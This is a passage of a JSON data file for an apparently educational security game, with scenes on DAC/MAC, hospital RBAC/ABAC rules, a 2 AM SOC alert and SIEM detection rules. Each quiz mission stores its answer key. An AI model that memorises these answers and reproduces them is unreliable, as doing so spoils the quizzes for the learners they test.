        "txt": "Cpl. Yusuf · clearance SECRET opens a TOP SECRET file.",
        "b": 1,
        "why": "Nobody reads above their clearance in MAC."
       }
      ],
      "ok": "✅ The server compared each <b>Clearance Level</b> with the file’s <b>Security Label</b> — users cannot change it.",
      "fx": [
       {
        "o": "gate",
        "do": "unlock"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Say who decides access in DAC",
      "sec": "dac",
      "say": "**Step 5.** Click **Dr. Huda**, the owner.",
      "q": "In DAC, who decides who can open a file?",
      "opts": [
       "The system, with labels",
       "The newest user",
       "The owner of the file",
       "The IT helpdesk"
      ],
      "ans": 2,
      "bad": {
       "0": "That is MAC.",
       "3": "Not in DAC."
      },
      "ok": "✅ In <b>DAC</b> the <b>owner</b> decides — like sharing a file in Google Drive.",
      "on": "owner"
     },
     {
      "k": "choose",
      "t": "Name the weakness of DAC",
      "sec": "dac",
      "say": "**Step 6.** Click the document **“Shared with Everyone”** — an owner shared it by mistake.",
      "q": "Why does DAC give lower security?",
      "opts": [
       "The system is too strict",
       "Files cannot be shared",
       "Users need a clearance",
       "One careless owner can give access to the wrong person"
      ],
      "ans": 3,
      "bad": {
       "0": "That describes MAC.",
       "1": "DAC is very flexible."
      },
      "ok": "✅ DAC is flexible but <b>one careless owner</b> can leak a file — so it has <b>lower security</b>.",
      "on": "leak",
      "fx": [
       {
        "o": "leak",
        "do": "badge",
        "v": "⚠ Leak",
        "c": "#dc2626"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Say what MAC compares",
      "sec": "mac",
      "say": "**Step 7.** Click the **MAC Clearance Server**.",
      "q": "What does the MAC system compare?",
      "opts": [
       "The owner’s wish with the user’s age",
       "The size of the file with the disk",
       "The user’s password with the file name",
       "The Security Label on the data with the user’s Clearance Level"
      ],
      "ans": 3,
      "bad": {
       "0": "Owners do not decide in MAC.",
       "2": "That is not what MAC compares."
      },
      "ok": "✅ <b>MAC</b> compares the <b>Security Label</b> of the data with the <b>Clearance Level</b> of the user.",
      "on": "macsrv",
      "fx": [
       {
        "o": "macsrv",
        "do": "pulse",
        "v": 2000
       }
      ]
     },
     {
      "k": "sort",
      "t": "Match 4 examples to DAC or MAC",
      "sec": "mac",
      "say": "**Step 8.** Click each example and decide: is it **DAC** (the owner decides) or **MAC** (the system decides by labels)?",
      "buckets": [
       {
        "l": "DAC",
        "c": "#0369a1"
       },
       {
        "l": "MAC",
        "c": "#7c2d12"
       }
      ],
      "items": [
       {
        "o": "gdrive",
        "txt": "Sharing a file in Google Drive.",
        "b": 0,
        "why": "The owner picks who can open it."
       },
       {
        "o": "winperm",
        "txt": "Setting File Permissions in Windows.",
        "b": 0,
        "why": "The owner sets the permissions."
       },
       {
        "o": "macsrv",
        "txt": "A military system with Secret and Top Secret labels.",
        "b": 1,
        "why": "The system decides from labels."
       },
       {
        "o": "govbld",
        "txt": "A government system where leaks are not acceptable.",
        "b": 1,
        "why": "Strict labels and clearances."
       }
      ],
      "ok": "✅ <b>DAC</b> is flexible and used every day; <b>MAC</b> is strict and used in military and government systems."
     }
    ]
   },
   "hospRbacAbac": {
    "title": "RBAC & ABAC on the Patient Database",
    "q": "How do roles and attributes control access?",
    "guide": "acModels",
    "icon": "🗄️",
    "tag": "AL NOOR HOSPITAL · DATABASE",
    "h3": "Al Noor Hospital — patient database",
    "story": "You are the **administrator** of the hospital's central **patient database**. Give each person the rights of their **role**, then protect the **payroll** system with **attributes**.",
    "env": {
     "floor": "#e4ebef",
     "wall": "#d6e4ea",
     "pat": "tile",
     "accent": "#0f766e",
     "win": true
    },
    "props": [
     {
      "t": "sign",
      "id": "sg",
      "x": 0,
      "z": -6.45,
      "y0": 6.1,
      "w": 9,
      "h": 0.95,
      "txt0": "AL NOOR HOSPITAL · PATIENT DATABASE",
      "nolabel": true
     },
     {
      "t": "db",
      "id": "db",
      "x": -3.2,
      "z": -3.6,
      "label": "Patient Database",
      "s": 1.15
     },
     {
      "t": "monitor",
      "id": "roles",
      "x": 0.8,
      "z": -6.45,
      "wall": true,
      "y0": 2.3,
      "w": 4.4,
      "label": "Role table",
      "txt": [
       "#b ROLE      PERMISSION",
       "#m Doctor     ?",
       "#m Nurse      ?",
       "#m Reception  ?"
      ],
      "stitle": "ROLES"
     },
     {
      "t": "person",
      "id": "doc",
      "x": -5.6,
      "z": -0.6,
      "c": "#ffffff",
      "style": "coat",
      "label": "Doctor",
      "hc": "#1f2937"
     },
     {
      "t": "person",
      "id": "nur",
      "x": -3.0,
      "z": -0.6,
      "style": "nurse",
      "label": "Nurse"
     },
     {
      "t": "person",
      "id": "rec",
      "x": -0.4,
      "z": -0.6,
      "c": "#0ea5e9",
      "style": "hijab",
      "hc": "#be185d",
      "label": "Reception"
     },
     {
      "t": "person",
      "id": "laila",
      "x": 2.2,
      "z": -0.6,
      "c": "#0ea5e9",
      "style": "hijab",
      "hc": "#7c3aed",
      "label": "Laila · job changed",
      "r": -10
     },
     {
      "t": "person",
      "id": "noura",
      "x": 4.8,
      "z": -0.6,
      "style": "nurse",
      "label": "Noura · new nurse",
      "r": -15,
      "hc": "#7c2d12"
     },
     {
      "t": "rack",
      "id": "payroll",
      "x": 5.6,
      "z": -3.8,
      "label": "Payroll System"
     },
     {
      "t": "pc",
      "id": "lg1",
      "x": -5.6,
      "z": 2.6,
      "label": "Login 1",
      "txt": [
       "#b PAYROLL LOGIN",
       "Device: Company laptop",
       "Place: Inside the hospital",
       "Time: 10:00 (work hours)"
      ],
      "stitle": "REQUEST",
      "mw": 1.5
     },
     {
      "t": "pc",
      "id": "lg2",
      "x": -2.4,
      "z": 2.6,
      "label": "Login 2",
      "txt": [
       "#b PAYROLL LOGIN",
       "Device: Personal phone",
       "Place: Home",
       "Time: 22:40 (night)"
      ],
      "stitle": "REQUEST",
      "mw": 1.5
     },
     {
      "t": "pc",
      "id": "lg3",
      "x": 0.8,
      "z": 2.6,
      "label": "Login 3",
      "txt": [
       "#b PAYROLL LOGIN",
       "Device: Company laptop",
       "Place: Home",
       "Time: 14:00 (work hours)"
      ],
      "stitle": "REQUEST",
      "mw": 1.5
     },
     {
      "t": "board",
      "id": "rbacboard",
      "x": 3.8,
      "z": 3.0,
      "label": "Role board",
      "w": 2.8,
      "h": 1.7,
      "txt": [
       "#b RBAC",
       "Role = group of rights",
       "Change the role,",
       "not 30 permissions"
      ],
      "stitle": "RBAC"
     },
     {
      "t": "plant",
      "id": "pl",
      "x": 8,
      "z": 2.6
     }
    ],
    "missions": [
     {
      "k": "form",
      "t": "Set the role permissions from the Example",
      "sec": "ex",
      "say": "**Step 1.** Click the **Patient Database**. Set what each role may do, exactly as in the guide Example: doctors read and update, nurses only read, reception sees appointment times but not medical notes.",
      "fields": [
       {
        "id": "d",
        "l": "Doctor",
        "opts": [
         "Appointments only",
         "Read and update records",
         "Read only"
        ],
        "ans": 1,
        "hint": "Doctors read and update."
       },
       {
        "id": "n",
        "l": "Nurse",
        "opts": [
         "Appointments only",
         "Read only",
         "Read and update records"
        ],
        "ans": 1,
        "hint": "Nurses can only read."
       },
       {
        "id": "r",
        "l": "Reception",
        "opts": [
         "Read and update records",
         "Read medical notes",
         "Appointment times only"
        ],
        "ans": 2,
        "hint": "Reception must not see medical notes."
       }
      ],
      "ok": "✅ <b>RBAC</b> groups permissions into <b>roles</b>. Each person gets the rights of their role.",
      "on": "db",
      "fx": [
       {
        "o": "roles",
        "do": "screen",
        "v": [
         "#b ROLE      PERMISSION",
         "#g Doctor     read + update",
         "#g Nurse      read only",
         "#g Reception  appointments"
        ]
       },
       {
        "o": "doc",
        "do": "badge",
        "v": "✏ Read + update",
        "c": "#16a34a"
       },
       {
        "o": "nur",
        "do": "badge",
        "v": "👁 Read only",
        "c": "#2563eb"
       },
       {
        "o": "rec",
        "do": "badge",
        "v": "📅 Appointments",
        "c": "#b45309"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Change Laila’s role after her promotion",
      "sec": "rbac",
      "say": "**Step 2.** **Laila** moved from **Reception** to **Nurse**. Click **Laila**.",
      "q": "What is the best way to give Laila her new rights?",
      "opts": [
       "Change her role from Reception to Nurse",
       "Give her the Doctor role",
       "Create a new person",
       "Edit all her permissions one by one"
      ],
      "ans": 0,
      "bad": {
       "2": "She is the same person — only the role changes.",
       "3": "That is slow and easy to get wrong. With RBAC you change the role."
      },
      "ok": "✅ With RBAC the administrator <b>changes the Role</b> instead of editing dozens of permissions.",
      "on": "laila",
      "fx": [
       {
        "o": "laila",
        "do": "badge",
        "v": "Role: Nurse",
        "c": "#2563eb"
       }
      ]
     },
     {
      "k": "form",
      "t": "Build the ABAC rule for the payroll system",
      "sec": "rbac",
      "say": "**Step 3.** Click the **Payroll System**. Build the **ABAC** rule from the guide: payroll only from a **company laptop**, **inside the office**, during **working hours**.",
      "fields": [
       {
        "id": "d",
        "l": "Device",
        "opts": [
         "Company laptop",
         "Personal phone",
         "Any device"
        ],
        "ans": 0,
        "hint": "The guide says company laptop."
       },
       {
        "id": "l",
        "l": "Location",
        "opts": [
         "At home",
         "Inside the office",
         "Anywhere"
        ],
        "ans": 1,
        "hint": "Inside the office."
       },
       {
        "id": "t",
        "l": "Time",
        "opts": [
         "Working hours",
         "Any time",
         "Night only"
        ],
        "ans": 0,
        "hint": "During working hours."
       }
      ],
      "ok": "✅ <b>ABAC</b> checks attributes: <b>device</b>, <b>location</b> and <b>time</b>.",
      "on": "payroll",
      "fx": [
       {
        "o": "payroll",
        "do": "pulse",
        "v": 2500
       },
       {
        "o": "payroll",
        "do": "badge",
        "v": "ABAC rule ON",
        "c": "#16a34a"
       }
      ]
     },
     {
      "k": "sort",
      "t": "Test 3 payroll logins against the rule",
      "sec": "rbac",
      "say": "**Step 4.** Click each **login** and decide: does the **ABAC rule** allow it?",
      "buckets": [
       {
        "l": "Allow",
        "c": "#16a34a"
       },
       {
        "l": "Deny",
        "c": "#dc2626"
       }
      ],
      "items": [
       {
        "o": "lg1",
        "txt": "Company laptop · inside the hospital · 10:00.",
        "b": 0,
        "why": "All three attributes match the rule."
       },
       {
        "o": "lg2",
        "txt": "Personal phone · home · 22:40.",
        "b": 1,
        "why": "Wrong device, place and time."
       },
       {
        "o": "lg3",
        "txt": "Company laptop · at home · 14:00.",
        "b": 1,
        "why": "Right device and time, but the location breaks the rule."
       }
      ],
      "ok": "✅ The rule works: only a login that matches <b>every attribute</b> gets in."
     },
     {
      "k": "choose",
      "t": "Say what RBAC groups into roles",
      "sec": "rbac",
      "say": "**Step 5.** Click the **Role board**.",
      "q": "What does RBAC group into roles?",
      "opts": [
       "Passwords",
       "Permissions",
       "Buildings",
       "Computers"
      ],
      "ans": 1,
      "bad": {
       "0": "Passwords are credentials, not what a role groups.",
       "2": "Not related."
      },
      "ok": "✅ A <b>role</b> is a group of <b>permissions</b> — such as student, teacher or administrator.",
      "on": "rbacboard"
     },
     {
      "k": "choose",
      "t": "Handle a job change with RBAC",
      "sec": "rbac",
      "say": "**Step 6.** **Noura** is a new nurse. Click **Noura**.",
      "q": "How do you give Noura everything a nurse needs?",
      "opts": [
       "Copy the Doctor’s password",
       "Give her the Nurse role — one step",
       "Give her full access to be safe",
       "Tick 30 permissions one by one"
      ],
      "ans": 1,
      "bad": {
       "0": "Never share passwords.",
       "3": "Slow and risky; the role does it in one step."
      },
      "ok": "✅ One <b>role</b> gives Noura exactly the nurse rights.",
      "on": "noura",
      "fx": [
       {
        "o": "noura",
        "do": "badge",
        "v": "Role: Nurse",
        "c": "#2563eb"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Name what ABAC checks",
      "sec": "rbac",
      "say": "**Step 7.** Click the **Payroll System**.",
      "q": "What does ABAC check before it allows access?",
      "opts": [
       "Only the owner’s decision",
       "Only the user’s role",
       "Only the file label",
       "Attributes such as department, device, location and time"
      ],
      "ans": 3,
      "bad": {
       "0": "That is DAC.",
       "1": "That is RBAC."
      },
      "ok": "✅ <b>ABAC</b> goes further than roles: it checks <b>attributes</b>.",
      "on": "payroll"
     },
     {
      "k": "sort",
      "t": "Decide 4 requests with roles",
      "sec": "rbac",
      "say": "**Step 8.** Use the **role table**. Click each person and decide: allowed or denied?",
      "buckets": [
       {
        "l": "Allow",
        "c": "#16a34a"
       },
       {
        "l": "Deny",
        "c": "#dc2626"
       }
      ],
      "items": [
       {
        "o": "rec",
        "txt": "Reception opens the medical notes of a patient.",
        "b": 1,
        "why": "Reception only sees appointment times."
       },
       {
        "o": "nur",
        "txt": "The nurse reads a patient record.",
        "b": 0,
        "why": "Nurses can read."
       },
       {
        "o": "doc",
        "txt": "The doctor updates a patient record.",
        "b": 0,
        "why": "Doctors can read and update."
       },
       {
        "o": "noura",
        "txt": "The nurse changes (updates) a patient record.",
        "b": 1,
        "why": "Nurses are read-only."
       }
      ],
      "ok": "✅ Roles make decisions fast: <b>look at the role, not at the person</b>."
     }
    ]
   },
   "socAlert": {
    "title": "The 2:00 AM Alert",
    "q": "How do auditing and monitoring catch suspicious activity?",
    "guide": "acModels",
    "icon": "🖥️",
    "tag": "AL NOOR HOSPITAL · SOC · NIGHT",
    "h3": "Al Noor Hospital — SOC, 02:00 AM",
    "story": "You are the **night-shift analyst** in the hospital's **Security Operations Center**. The **monitoring system** has just raised an alert about a **reception** account.",
    "env": {
     "floor": "#1b2a41",
     "wall": "#172a46",
     "pat": "grid",
     "night": true,
     "accent": "#0ea5e9"
    },
    "props": [
     {
      "t": "sign",
      "id": "sg",
      "x": 0,
      "z": -6.45,
      "y0": 6.1,
      "w": 8,
      "h": 0.95,
      "txt0": "AL NOOR HOSPITAL · SOC",
      "nolabel": true
     },
     {
      "t": "wall",
      "id": "wall",
      "x": 0,
      "z": -6.35,
      "y0": 1.9,
      "w": 6.4,
      "h": 2.7,
      "label": "SIEM video wall",
      "txt": [
       "#g ALL SYSTEMS NORMAL",
       "#m 02:00 AM · 0 alerts"
      ],
      "stitle": "SIEM",
      "theme": {
       "bg": "#07121f",
       "bar": "#0f766e"
      }
     },
     {
      "t": "pc",
      "id": "logpc",
      "x": -4.8,
      "z": -2.6,
      "label": "Audit Log",
      "txt": [
       "#b AUDIT LOG",
       "07:58 dr.omar OPEN 1 file",
       "08:15 laila READ 1 file",
       "09:02 rec-sara VIEW appts",
       "02:00 rec-nour OPEN 312 files"
      ],
      "stitle": "AUDIT LOG",
      "theme": {
       "bg": "#07121f"
      }
     },
     {
      "t": "pc",
      "id": "term",
      "x": -0.6,
      "z": -2.6,
      "label": "SOC Terminal",
      "txt": [
       "#g SOC console ready",
       "#m Type a command…"
      ],
      "stitle": "TERMINAL",
      "theme": {
       "bg": "#020617",
       "bar": "#14532d"
      }
     },
     {
      "t": "person",
      "id": "analyst",
      "x": 3.2,
      "z": -1.6,
      "c": "#0f172a",
      "style": "suit",
      "label": "You · SOC analyst",
      "r": -10
     },
     {
      "t": "server",
      "id": "logsrv",
      "x": 6.4,
      "z": -3.4,
      "label": "Log server"
     },
     {
      "t": "person",
      "id": "nour",
      "x": -6.4,
      "z": 1.2,
      "c": "#0ea5e9",
      "style": "hijab",
      "hc": "#be185d",
      "label": "rec-nour · Reception",
      "r": 15
     },
     {
      "t": "folder",
      "id": "logs",
      "x": -3.4,
      "z": 1.4,
      "label": "Audit Log files",
      "c": "#f59e0b",
      "s": 1.3
     },
     {
      "t": "safe",
      "id": "vault",
      "x": 0.6,
      "z": 1.0,
      "label": "Protected log vault"
     },
     {
      "t": "monitor",
      "id": "ev1",
      "x": -6.2,
      "z": 3.4,
      "w": 1.9,
      "label": "Event A",
      "txt": [
       "#r 40 FAILED",
       "#r LOGINS in",
       "#r 2 minutes"
      ],
      "stitle": "EVENT"
     },
     {
      "t": "monitor",
      "id": "ev2",
      "x": -3.6,
      "z": 3.4,
      "w": 1.9,
      "label": "Event B",
      "txt": [
       "#r SAME USER:",
       "#r Saudi Arabia",
       "#r + Germany 5 min"
      ],
      "stitle": "EVENT"
     },
     {
      "t": "monitor",
      "id": "ev3",
      "x": -1.0,
      "z": 3.4,
      "w": 1.9,
      "label": "Event C",
      "txt": [
       "#r 8 GB DOWNLOAD",
       "#r at 03:00",
       "#r by a clerk"
      ],
      "stitle": "EVENT"
     },
     {
      "t": "monitor",
      "id": "ev4",
      "x": 1.6,
      "z": 3.4,
      "w": 1.9,
      "label": "Event D",
      "txt": [
       "#g 1 login at",
       "#g 08:05 from",
       "#g the hospital"
      ],
      "stitle": "EVENT"
     },
     {
      "t": "plant",
      "id": "pl",
      "x": 8.2,
      "z": 2
     }
    ],
    "missions": [
     {
      "k": "pick",
      "t": "Open the SIEM alert on the video wall",
      "sec": "ex",
      "say": "**Step 1.** It is **2:00 AM**. The **video wall** shows a red **alert** from the **Monitoring System**. Click the **video wall** to open it.",
      "on": "wall",
      "ok": "✅ The <b>SIEM</b> alert: a reception account opened <b>312 patient files</b> at 2:00 AM. The Monitoring System noticed what no person would at night.",
      "no": {},
      "fx": [
       {
        "o": "wall",
        "do": "glow"
       },
       {
        "o": "wall",
        "do": "screen",
        "v": [
         "#r ⚠ SIEM ALERT 02:00",
         "Account: rec-nour (Reception)",
         "#r Opened 312 patient files",
         "#m Normal for this account: 8 a day"
        ]
       }
      ],
      "pre": [
       {
        "o": "wall",
        "do": "screen",
        "v": [
         "#r ⚠ SIEM ALERT",
         "#r 02:00 AM · reception account",
         "#y Click to open"
        ]
       },
       {
        "o": "wall",
        "do": "glow",
        "v": "#ef4444"
       }
      ],
      "mark": "✓"
     },
     {
      "k": "choose",
      "t": "Find the suspicious entry in the Audit Log",
      "sec": "audit",
      "say": "**Step 2.** Click the **Audit Log** screen and find the suspicious entry.",
      "q": "Which Audit Log entry is suspicious?",
      "opts": [
       "08:15 · laila · READ 1 patient file",
       "02:00 · rec-nour · OPEN 312 patient files",
       "09:02 · rec-sara · VIEW appointment times",
       "07:58 · dr.omar · OPEN 1 patient file"
      ],
      "ans": 1,
      "ok": "✅ A reception account opening <b>312 files at 2:00 AM</b> is not normal work.",
      "on": "logpc",
      "fx": [
       {
        "o": "logpc",
        "do": "screen",
        "v": [
         "#b AUDIT LOG",
         "#m 07:58 dr.omar OPEN 1",
         "#m 08:15 laila READ 1",
         "#r 02:00 rec-nour OPEN 312"
        ]
       }
      ]
     },
     {
      "k": "form",
      "t": "Answer the 5 questions of a good log entry",
      "sec": "audit",
      "say": "**Step 3.** A good log entry answers **Who, What, When, Where** and **Result**. Click the **Audit Log** again and fill in the entry.",
      "fields": [
       {
        "id": "who",
        "l": "Who?",
        "opts": [
         "dr.omar (Doctor)",
         "laila (Nurse)",
         "rec-nour (Reception)"
        ],
        "ans": 2,
        "hint": "The entry names rec-nour."
       },
       {
        "id": "what",
        "l": "What?",
        "opts": [
         "Opened 312 patient files",
         "Changed a password",
         "Printed one appointment"
        ],
        "ans": 0,
        "hint": "The alert says 312 files were opened."
       },
       {
        "id": "when",
        "l": "When?",
        "opts": [
         "11:30 PM",
         "08:15 AM",
         "02:00 AM"
        ],
        "ans": 2,
        "hint": "It happened at 2:00 AM."
       },
       {
        "id": "where",
        "l": "Where?",
        "opts": [
         "The cafeteria Wi-Fi",
         "The pharmacy printer",
         "Patient Records Database"
        ],
        "ans": 2,
        "hint": "The patient records database."
       },
       {
        "id": "res",
        "l": "Result?",
        "opts": [
         "Success — the files opened",
         "Unknown",
         "Blocked — nothing happened"
        ],
        "ans": 0,
        "hint": "The attacker got in, so the result is success."
       }
      ],
      "ok": "✅ <b>Who, What, When, Where, Result</b> — five answers make a log entry useful as evidence.",
      "on": "logpc"
     },
     {
      "k": "cmd",
      "t": "Lock the account with a SOC command",
      "sec": "ex",
      "say": "**Step 4.** Click the **SOC Terminal**. Lock the account: type  <b>lock account rec-nour</b>  and press Enter.",
      "cmds": [
       {
        "accept": [
         "lock account rec-nour",
         "lock rec-nour",
         "lock user rec-nour"
        ],
        "out": [
         "#g Account rec-nour LOCKED",
         "#g Active sessions closed"
        ],
        "fx": [
         {
          "o": "nour",
          "do": "badge",
          "v": "🔒 Locked",
          "c": "#dc2626"
         }
        ],
        "hint": "Type: lock account rec-nour"
       }
      ],
      "ok": "✅ The account is <b>locked</b>: the attacker is out and the alert stops growing.",
      "q": "Type the command and press <b>Enter</b>.",
      "screen": "term",
      "prompt": "soc>",
      "on": "term",
      "fx": [
       {
        "o": "wall",
        "do": "screen",
        "v": [
         "#g ACCOUNT LOCKED",
         "rec-nour · 02:07 AM",
         "#m Incident open"
        ]
       }
      ]
     },
     {
      "k": "drag",
      "t": "Protect the logs from being deleted",
      "sec": "audit",
      "say": "**Step 5.** Attackers try to **delete logs** to hide their tracks. Press the **Audit Log files**, hold, and drag them into the **Protected log vault**.",
      "ok": "✅ Logs in a protected vault cannot be changed or deleted — the evidence stays safe.",
      "fx": [
       {
        "o": "logs",
        "do": "badge",
        "v": "🛡 Protected",
        "c": "#16a34a"
       },
       {
        "o": "vault",
        "do": "unlock"
       }
      ],
      "nope": "Drop the files on the <b>Protected log vault</b>.",
      "from": "logs",
      "to": "vault"
     },
     {
      "k": "choose",
      "t": "Say what an Audit Log is like",
      "sec": "audit",
      "say": "**Step 6.** Click the **Log server**.",
      "q": "What is an Audit Log like?",
      "opts": [
       "A phone book",
       "A black box recorder for the system",
       "A video game",
       "A garbage bin for old files"
      ],
      "ans": 1,
      "bad": {
       "0": "It records events, not phone numbers.",
       "3": "It keeps important evidence, it is not rubbish."
      },
      "ok": "✅ Like a flight’s <b>black box</b>, the <b>Audit Log</b> records every important event.",
      "on": "logsrv"
     },
     {
      "k": "pick",
      "t": "Recognise a warning pattern",
      "sec": "mon",
      "say": "**Step 7.** Four events are on the screens. Click the **three** that match the **warning patterns** from the guide: repeated failed logins, two countries within minutes, a large download at night.",
      "on": [
       "ev1",
       "ev2",
       "ev3"
      ],
      "ok": "✅ Failed logins, two countries in minutes and a big night download are patterns a <b>SIEM</b> looks for.",
      "no": {
       "ev4": "One normal login from the hospital at 08:05 is not a warning pattern."
      }
     },
     {
      "k": "choose",
      "t": "Say what the SOC is",
      "sec": "mon",
      "say": "**Step 8.** Click the **SOC analyst** (you).",
      "q": "What is the SOC?",
      "opts": [
       "The team and room where analysts respond fast to alerts",
       "A hospital cafeteria",
       "A kind of firewall",
       "A type of password"
      ],
      "ans": 0,
      "bad": {
       "1": "It is the Security Operations Center.",
       "3": "SOC is a place and team."
      },
      "ok": "✅ The <b>Security Operations Center</b>: analysts who respond fast when the SIEM raises an alert.",
      "on": "analyst"
     },
     {
      "k": "order",
      "t": "Put the incident in the right order",
      "sec": "ex",
      "say": "**Step 9.** Put the incident from the guide Example in the right order.",
      "items": [
       "The monitoring system notices 312 files opened at 2:00 AM",
       "An alert reaches the security team",
       "The account is locked",
       "The Audit Log shows exactly which files were requested"
      ],
      "ok": "✅ <b>Notice → alert → lock → investigate.</b> Monitoring is fast; the Audit Log is the evidence.",
      "ofx": [
       {
        "o": "wall",
        "do": "screen",
        "v": [
         "#y 1 NOTICE",
         "312 files at 02:00"
        ]
       },
       {
        "o": "wall",
        "do": "screen",
        "v": [
         "#y 1 NOTICE",
         "#r 2 ALERT sent to SOC"
        ]
       },
       {
        "o": "wall",
        "do": "screen",
        "v": [
         "#y 1 NOTICE",
         "#r 2 ALERT",
         "#g 3 ACCOUNT LOCKED"
        ]
       },
       {
        "o": "wall",
        "do": "screen",
        "v": [
         "#y 1 NOTICE",
         "#r 2 ALERT",
         "#g 3 ACCOUNT LOCKED",
         "#b 4 AUDIT LOG: files listed"
        ]
       }
      ]
     }
    ]
   },
   "siemRules": {
    "title": "Continuous Monitoring with a SIEM",
    "q": "How does a SIEM watch systems around the clock?",
    "guide": "acModels",
    "icon": "📡",
    "tag": "AL NOOR HOSPITAL · SIEM",
    "h3": "Al Noor Hospital — SIEM platform",
    "story": "One analyst cannot read every log by hand. Connect the hospital's **log sources** to the **SIEM** and switch on its **detection rules**.",
    "env": {
     "floor": "#1b2a41",
     "wall": "#172a46",
     "pat": "grid",
     "night": true,
     "accent": "#0ea5e9"
    },
    "props": [
     {
      "t": "sign",
      "id": "sg",
      "x": 0,
      "z": -6.45,
      "y0": 6.1,
      "w": 8,
      "h": 0.95,
      "txt0": "AL NOOR HOSPITAL · SIEM",
      "nolabel": true
     },
     {
      "t": "server",
      "id": "src1",
      "x": -6.2,
      "z": -3.2,
      "label": "Server logs"
     },
     {
      "t": "fw",
      "id": "fw",
      "x": -3.4,
      "z": -3.2,
      "label": "Firewall logs",
      "s": 0.8
     },
     {
      "t": "pc",
      "id": "src3",
      "x": -0.6,
      "z": -3.0,
      "label": "Computer logs",
      "txt": [
       "#b WORKSTATION",
       "#m sends logs…"
      ],
      "stitle": "PC",
      "mw": 1.4
     },
     {
      "t": "rack",
      "id": "siem",
      "x": 3.0,
      "z": -3.6,
      "label": "SIEM platform"
     },
     {
      "t": "monitor",
      "id": "alert",
      "x": 6.6,
      "z": -3.4,
      "w": 2.2,
      "label": "Alert screen",
      "txt": [
       "#g No alerts"
      ],
      "stitle": "ALERT"
     },
     {
      "t": "person",
      "id": "analyst",
      "x": 5.6,
      "z": -0.2,
      "c": "#0f172a",
      "style": "suit",
      "label": "SOC analyst",
      "r": -15
     },
     {
      "t": "board",
      "id": "rules",
      "x": -1.8,
      "z": 0.6,
      "w": 3.4,
      "h": 1.9,
      "label": "Detection rules",
      "txt": [
       "#m Rules: not set yet"
      ],
      "stitle": "RULES"
     },
     {
      "t": "sign",
      "id": "clock",
      "x": 0.8,
      "z": 0.2,
      "y0": 1.5,
      "w": 2.6,
      "h": 0.8,
      "txt0": "⏰ 24 / 7",
      "label": "Monitoring clock",
      "nolabel": true
     },
     {
      "t": "box",
      "id": "evid",
      "x": -6.2,
      "z": 0.6,
      "w": 1.4,
      "h": 1.1,
      "d": 1.1,
      "c": "#7c3aed",
      "label": "Digital evidence"
     },
     {
      "t": "doc",
      "id": "iso",
      "x": 3.6,
      "z": 0.8,
      "label": "ISO 27001 plaque",
      "hc": "#0f766e",
      "icon": "🏅",
      "y0": 1.3,
      "txt": "ISO 27001\nKeep and review security logs.",
      "w": 1.5,
      "h": 1.9
     },
     {
      "t": "monitor",
      "id": "e1",
      "x": -6.4,
      "z": 3.4,
      "w": 1.7,
      "label": "Event 1",
      "txt": [
       "#r 40 FAILED",
       "#r LOGINS in",
       "#r 2 minutes"
      ],
      "stitle": "EVENT"
     },
     {
      "t": "monitor",
      "id": "e2",
      "x": -4.2,
      "z": 3.4,
      "w": 1.7,
      "label": "Event 2",
      "txt": [
       "#g Dr. Omar login",
       "#g 08:05 from",
       "#g the hospital"
      ],
      "stitle": "EVENT"
     },
     {
      "t": "monitor",
      "id": "e3",
      "x": -2.0,
      "z": 3.4,
      "w": 1.7,
      "label": "Event 3",
      "txt": [
       "#r Same user:",
       "#r Saudi Arabia",
       "#r + Germany 5 min"
      ],
      "stitle": "EVENT"
     },
     {
      "t": "monitor",
      "id": "e4",
      "x": 0.2,
      "z": 3.4,
      "w": 1.7,
      "label": "Event 4",
      "txt": [
       "#g Nurse prints",
       "#g a lab report",
       "#g at 11:00"
      ],
      "stitle": "EVENT"
     },
     {
      "t": "monitor",
      "id": "e5",
      "x": 2.4,
      "z": 3.4,
      "w": 1.7,
      "label": "Event 5",
      "txt": [
       "#r 8 GB download",
       "#r at 03:00",
       "#r by a clerk"
      ],
      "stitle": "EVENT"
     },
     {
      "t": "monitor",
      "id": "e6",
      "x": 4.6,
      "z": 3.4,
      "w": 1.7,
      "label": "Event 6",
      "txt": [
       "#g Laila changes",
       "#g her own",
       "#g password"
      ],
      "stitle": "EVENT"
     }
    ],
    "missions": [
     {
      "k": "pick",
      "t": "Connect 3 log sources to the SIEM",
      "sec": "mon",
      "say": "**Step 1.** A **SIEM** collects logs from servers, firewalls and computers in one place. Click the **three log sources** to connect them.",
      "on": [
       "src1",
       "fw",
       "src3"
      ],
      "ok": "✅ Three log sources now feed one <b>SIEM</b> — one place to see the whole picture.",
      "no": {
       "evid": "That is evidence, not a log source."
      },
      "pfx": {
       "src1": {
        "o": "l1",
        "do": "show"
       },
       "fw": {
        "o": "l2",
        "do": "show"
       },
       "src3": {
        "o": "l3",
        "do": "show"
       }
      }
     },
     {
      "k": "form",
      "t": "Switch on the 3 detection rules from the guide",
      "sec": "mon",
      "say": "**Step 2.** Click the **SIEM**. Switch **ON** the three rules from the guide and keep the normal one **OFF**.",
      "fields": [
       {
        "id": "a",
        "l": "Repeated failed logins",
        "opts": [
         "ON",
         "OFF"
        ],
        "ans": 0,
        "hint": "The guide lists this as a pattern."
       },
       {
        "id": "b",
        "l": "Logins from two countries within minutes",
        "opts": [
         "ON",
         "OFF"
        ],
        "ans": 0,
        "hint": "The guide lists this pattern."
       },
       {
        "id": "c",
        "l": "Large download at night",
        "opts": [
         "ON",
         "OFF"
        ],
        "ans": 0,
        "hint": "The guide lists this pattern."
       },
       {
        "id": "d",
        "l": "One normal login at 08:00",
        "opts": [
         "ON",
         "OFF"
        ],
        "ans": 1,
        "hint": "A normal login should not raise alerts."
       }
      ],
      "ok": "✅ The SIEM now looks for the <b>three patterns</b> from the guide.",
      "on": "siem",
      "fx": [
       {
        "o": "rules",
        "do": "screen",
        "v": [
         "#g ON  failed logins",
         "#g ON  two countries",
         "#g ON  night download",
         "#m OFF normal login"
        ]
       },
       {
        "o": "siem",
        "do": "pulse",
        "v": 2500
       }
      ]
     },
     {
      "k": "seq",
      "t": "Follow an event from log source to analyst",
      "sec": "mon",
      "say": "**Step 3.** Follow what happens: click the **Server logs**, then the **SIEM**, then the **Alert screen**, then the **SOC analyst**.",
      "on": [
       "src1",
       "siem",
       "alert",
       "analyst"
      ],
      "ok": "✅ Log → SIEM → <b>Alert</b> → analyst in the <b>SOC</b>. The SIEM raises the alert so people can respond fast.",
      "steps": [
